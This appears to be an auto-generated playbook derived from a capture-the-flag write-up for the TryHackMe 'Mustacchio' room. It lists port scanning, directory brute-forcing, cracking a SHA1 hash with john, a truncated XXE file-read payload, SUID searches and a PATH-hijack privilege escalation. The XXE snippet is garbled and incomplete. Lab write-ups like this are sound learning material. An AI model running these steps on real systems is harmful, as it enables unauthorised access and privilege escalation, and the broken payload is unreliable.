# Mustacchio

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5775BD3FDE8F3395`
> Repository: Slowdeb/Tryhackme
> Original path: Mustacchio.md
> Source: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Mustacchio.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xxe`
**Platform:** Unknown
**Difficulty:** easy

## Description

Public write-up for Mustacchio.

## Concept

Reproduce the documented solution for Mustacchio and recover the flag.

## Objective

Reproduce the documented solution for Mustacchio and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, gobuster, strings, file, john

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -p- mustacchio.thm -oN nmap.txt

mustacchio.thm → you can add the ip of the room to /etc/hosts

-Pn → To bypass the blocking of ping probes

-sV → To determine service/version info

-p-  →  Scan all ports

-oN → Save scan to a file
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gobuster dir --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt --url http://mustacchio.thm/ -x .txt,.cgi,.php,.log,.bak,.xxx,.old

dir             → for directory brute-force

--wordlist   → Path of the wordlist

--url           →  Specify the url path

-x              → File extensions to search for
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
john user_hash --format=Raw-SHA1 --wordlist=/usr/share/wordlists/rockyou.txt
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
]>

  Joe Hamd
  
  &file;
```

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
find / -perm -4000 -type f -exec ls -la {} 2>/dev/null \;
find / -uid 0 -perm -4000 -type f 2>/dev/null
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
cd /tmp
echo '/bin/bash' > tail
chmod 777 tail
export PATH=/tmp:$PATH
```

## Source

- Repository: `Slowdeb/Tryhackme`
- Path: `Mustacchio.md`
- Commit: `807db1d1d877ac045e0523a5e2aa5c4c3f273452`
- URL: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Mustacchio.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
